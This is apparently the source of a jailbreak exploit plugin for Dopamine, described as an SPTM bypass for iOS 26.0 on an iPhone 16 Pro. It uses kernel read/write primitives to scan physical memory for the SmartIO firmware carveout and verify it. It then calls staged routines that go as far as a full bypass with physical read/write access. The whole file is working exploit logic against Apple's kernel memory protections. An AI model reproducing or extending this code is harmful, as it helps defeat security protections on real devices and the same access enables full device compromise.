/*
 * smartio_sptm.m — SmartIO SPTM bypass plugin for Dopamine
 * iOS 26.0 (23A341) / t8140 / iPhone 16 Pro
 *
 * Glue layer between Dopamine's plugin system and the SmartIO firmware stage.
 * Discovers the SmartIO firmware carveout in DRAM, verifies it, then invokes
 * the appropriate stage (read-only probe → write proof → full bypass).
 *
 * Prerequisites (guaranteed by Dopamine before this plugin runs):
 *   - Kernel exploit (silentIO.m) has registered kread/kwrite primitives
 *   - libjailbreak info + translation modules are initialized
 *   - IOSurface primitives (kalloc, kmap) are registered
 */
#import <Foundation/Foundation.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <stdbool.h>

#include "primitives.h"
#include "translation.h"
#include "info.h"
#include "kernel.h"
#include "pte.h"
#include "kernel_offsets_26_0.h"
#include "smartio_fw_offsets.h"
#include "smartio_stage.h"

extern int smartio_fw_stage_init(uint64_t carveout_pa, uint64_t carveout_size);
extern int smartio_fw_stage_probe(void);
extern int smartio_fw_write64(uint64_t pa, uint64_t val);

extern int smartio_physrw_bootstrap(uint64_t carveout_pa, uint64_t carveout_size);
extern int smartio_phase1_run(uint64_t carveout_pa, uint64_t carveout_size);

extern int smartio_stage_b_run(void);
extern int smartio_stage_c_run(uint64_t carveout_pa, uint64_t carveout_size);

// ================================================================
// Carveout Discovery
// ================================================================

static int verify_carveout_at(uint64_t pa)
{
    int checks = 0;

    /* Check 1: patchbay TLV — printable ASCII tag + valid u32 size */
    uint64_t pb_kva = phystokv(pa + FW_PATCHBAY_VM);
    uint64_t tag_raw = kread64(pb_kva);
    uint8_t b0 = tag_raw & 0xFF;
    uint8_t b1 = (tag_raw >> 8) & 0xFF;

    if (b0 >= 'A' && b0 <= 'Z' && b1 >= 'A' && b1 <= 'z') {
        uint32_t sz = (uint32_t)(kread64(pb_kva + 4) & 0xFFFFFFFF);
        if (sz > 0 && sz <= 256) {
            printf("[P0] check1: patchbay tag OK, entry size=%u\n", sz);
            checks++;
        }
    }

    /* Check 2: page table L1[0] — valid table descriptor pointing within carveout */
    uint64_t pt_kva = phystokv(pa + FW_PAGE_TABLES_VM);
    uint64_t l1e = kread64(pt_kva);

    if ((l1e & 3) == 3) {
        uint64_t l1e_pa = l1e & PTE_L3_OUT_MASK;
        if (l1e_pa >= pa && l1e_pa < pa + FW_IMAGE_SIZE_MAX) {
            printf("[P0] check2: L1[0]=%llx -> PA %llx within carveout OK\n",
                   (unsigned long long)l1e, (unsigned long long)l1e_pa);
            checks++;
        }
    }

    /* Check 3: FRAME_WATERMARK scan — sample at expected frame boundaries */
    uint64_t img_kva = phystokv(pa);
    for (uint64_t off = 0xE8; off + FRAME_SIZE <= FW_IMAGE_SIZE_MAX; off += FRAME_SIZE) {
        uint64_t val = kread64(img_kva + off);
        if (val == FRAME_WATERMARK) {
            printf("[P0] check3: watermark at +%llx OK\n", (unsigned long long)off);
            checks++;
            break;
        }
    }

    if (checks < 3) {
        for (uint64_t off = 0xE8; off + 8 <= 0x80000 && checks < 3; off += 0x100) {
            uint64_t val = kread64(img_kva + off);
            if (val == FRAME_WATERMARK) {
                printf("[P0] check3: watermark at +%llx (broad) OK\n",
                       (unsigned long long)off);
                checks++;
                break;
            }
        }
    }

    printf("[P0] structural verification: %d/3\n", checks);
    return checks >= 2 ? 0 : -1;
}

static uint64_t discover_carveout(void)
{
    printf("[P0] === SmartIO Carveout Discovery ===\n");

    /* Get our process's pmap → ttep_pa to anchor DRAM scan range.
     * Uses the same libjailbreak APIs as smartio_bootstrap.c. */
    uint64_t proc = proc_find(getpid());
    if (!proc) {
        printf("[P0] proc_find failed\n");
        return 0;
    }
    uint64_t task   = proc_task(proc);
    uint64_t vm_map = kread_ptr(task + koffsetof(task, map));
    uint64_t pmap   = kread_ptr(vm_map + koffsetof(vm_map, pmap));
    if (!pmap) {
        printf("[P0] pmap resolution failed\n");
        return 0;
    }

    uint64_t ttep_pa = kread64(pmap + koffsetof(pmap, ttep));
    if (!ttep_pa) {
        printf("[P0] ttep_pa is zero\n");
        return 0;
    }

    printf("[P0] proc=%llx pmap=%llx ttep_pa=%llx\n",
           (unsigned long long)proc,
           (unsigned long long)pmap,
           (unsigned long long)ttep_pa);

    /* Scan range: DRAM around ttep_pa, 2MB-aligned (carveouts are iBoot-allocated) */
    uint64_t dram_base = ttep_pa & ~0x3FFFFFFFULL;
    uint64_t scan_start = dram_base;
    uint64_t scan_end   = dram_base + 0x200000000ULL;
    uint64_t step       = FW_CARVEOUT_MAP_SIZE;
    uint64_t total      = (scan_end - scan_start) / step;

    printf("[P0] scan range: %llx..%llx (%llu candidates, step %llx)\n",
           (unsigned long long)scan_start,
           (unsigned long long)scan_end,
           (unsigned long long)total,
           (unsigned long long)step);

    /* Quick scan: check patchbay TLV ASCII tag at +0x43000 */
    uint64_t candidates[32];
    int ncand = 0;

    for (uint64_t pa = scan_start; pa < scan_end && ncand < 32; pa += step) {
        uint64_t kva = phystokv(pa + FW_PATCHBAY_VM);
        uint64_t tag_raw = kread64(kva);
        uint8_t b0 = tag_raw & 0xFF;
        uint8_t b1 = (tag_raw >> 8) & 0xFF;

        if (b0 >= 'A' && b0 <= 'Z' && b1 >= 'A' && b1 <= 'z') {
            printf("[P0] candidate: PA=%llx\n", (unsigned long long)pa);
            candidates[ncand++] = pa;
        }
    }

    printf("[P0] quick scan: %d candidate(s)\n", ncand);

    /* Verify each candidate with 2-of-3 structural checks */
    for (int i = 0; i < ncand; i++) {
        if (verify_carveout_at(candidates[i]) == 0) {
            printf("[P0] CARVEOUT VERIFIED: PA=%llx KVA=%llx\n",
                   (unsigned long long)candidates[i],
                   (unsigned long long)phystokv(candidates[i]));
            return candidates[i];
        }
    }

    printf("[P0] no verified carveout found\n");
    return 0;
}

// ================================================================
// Dopamine Plugin Interface
// ================================================================

int exploit_init(const char *flavor)
{
    printf("============================================\n");
    printf("[sptm] SmartIO SPTM Bypass — A18 Pro (t8140)\n");
    printf("[sptm] iOS 26.0 (23A341) / xnu-12377\n");
    printf("[sptm] flavor=%s\n", flavor ? flavor : "(null)");
    printf("[sptm] SMARTIO_MAX_STAGE=%d\n", SMARTIO_MAX_STAGE);
    printf("============================================\n");
    fflush(stdout);

    uint64_t carveout_pa = discover_carveout();
    if (!carveout_pa) {
        printf("[sptm] FAIL: SmartIO firmware carveout not found\n");
        fflush(stdout);
        return -1;
    }

    printf("[sptm] carveout PA=%llx size=%llx\n",
           (unsigned long long)carveout_pa,
           (unsigned long long)FW_CARVEOUT_MAP_SIZE);
    fflush(stdout);

    int r;

#if SMARTIO_MAX_STAGE >= 5
    printf("[sptm] === Stage 5: Full SPTM bypass bootstrap ===\n");
    fflush(stdout);
    r = smartio_physrw_bootstrap(carveout_pa, FW_CARVEOUT_MAP_SIZE);
    if (r != 0) {
        printf("[sptm] bootstrap failed: %d\n", r);
        fflush(stdout);
        return r;
    }
    printf("[sptm] SPTM bypass complete — physrw_pte active\n");
    fflush(stdout);
    return 0;

#elif SMARTIO_MAX_STAGE >= 3
    printf("[sptm] === Stage 3: .ips gold-standard proof ===\n");
    fflush(stdout);
    r = smartio_fw_stage_init(carveout_pa, FW_CARVEOUT_MAP_SIZE);
    if (r != 0) {
        printf("[sptm] fw_stage_init failed: %d\n", r);
        fflush(stdout);
        return r;
    }
    r = smartio_stage_c_run(carveout_pa, FW_CARVEOUT_MAP_SIZE);
    printf("[sptm] stage C returned: %d\n", r);
    fflush(stdout);
    return r;

#elif SMARTIO_MAX_STAGE >= 2
    printf("[sptm] === Stage 2: Firmware write mechanism proof ===\n");
    fflush(stdout);
    r = smartio_fw_stage_init(carveout_pa, FW_CARVEOUT_MAP_SIZE);
    if (r != 0) {
        printf("[sptm] fw_stage_init failed: %d\n", r);
        fflush(stdout);
        return r;
    }
    r = smartio_fw_stage_probe();
    if (r != 0) {
        printf("[sptm] phase-1 probe failed: %d (not writable)\n", r);
        fflush(stdout);
        return r;
    }
    r = smartio_stage_b_run();
    printf("[sptm] stage B returned: %d\n", r);
    fflush(stdout);
    return r;

#else
    printf("[sptm] === Stage 1: Read-only probe (zero writes) ===\n");
    fflush(stdout);
    r = smartio_phase1_run(carveout_pa, FW_CARVEOUT_MAP_SIZE);
    printf("[sptm] phase1 returned: %d\n", r);
    printf("[sptm] Stage 1 complete — returning failure to halt bootstrap\n");
    printf("[sptm] (this is intentional: stage 1 is diagnostic only)\n");
    fflush(stdout);
    return -99;
#endif
}

int exploit_deinit(void)
{
    printf("[sptm] exploit_deinit\n");
    return 0;
}
